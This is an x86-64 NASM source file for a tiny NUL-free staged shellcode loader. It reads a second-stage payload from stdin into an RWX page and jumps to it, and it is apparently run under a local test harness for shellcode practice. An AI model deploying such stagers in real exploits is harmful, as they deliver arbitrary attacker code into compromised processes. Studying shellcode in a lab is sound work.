; staged.asm — tiny first-stage that reads a second-stage payload from
; stdin (up to 1024 bytes) and jumps into it.
;
; Build:   nasm -f bin staged.asm -o staged.bin
;
; The harness (sc_test.c) calls our shellcode with rdi = address of
; the RWX page we're running from. We read stage 2 into [page + 0x40]
; — 64 bytes ahead of stage 1 — so it doesn't collide with our own
; bytes (this stage 1 is well under 64 bytes).
;
; 19 bytes, no NUL bytes.
;
; Usage:
;     cat stage2.bin >> staged_with_stage2.in     # staged.bin + stage2
;     # Actually: stage1 reads stage2 from stdin AFTER it starts.
;     # So:  cat stage2.bin | ./sc_test staged.bin

bits 64
org 0

    mov   rsi, rdi                  ; rsi = page address (passed in rdi)
    add   rsi, 0x40                 ; rsi = stage 2 buffer (page + 64)
    xor   eax, eax                  ; SYS_READ = 0
    xor   edi, edi                  ; fd = 0 (stdin)
    xor   edx, edx
    mov   dh, 0x04                  ; rdx = 0x0400 = 1024 (max bytes)
    syscall
    jmp   rsi
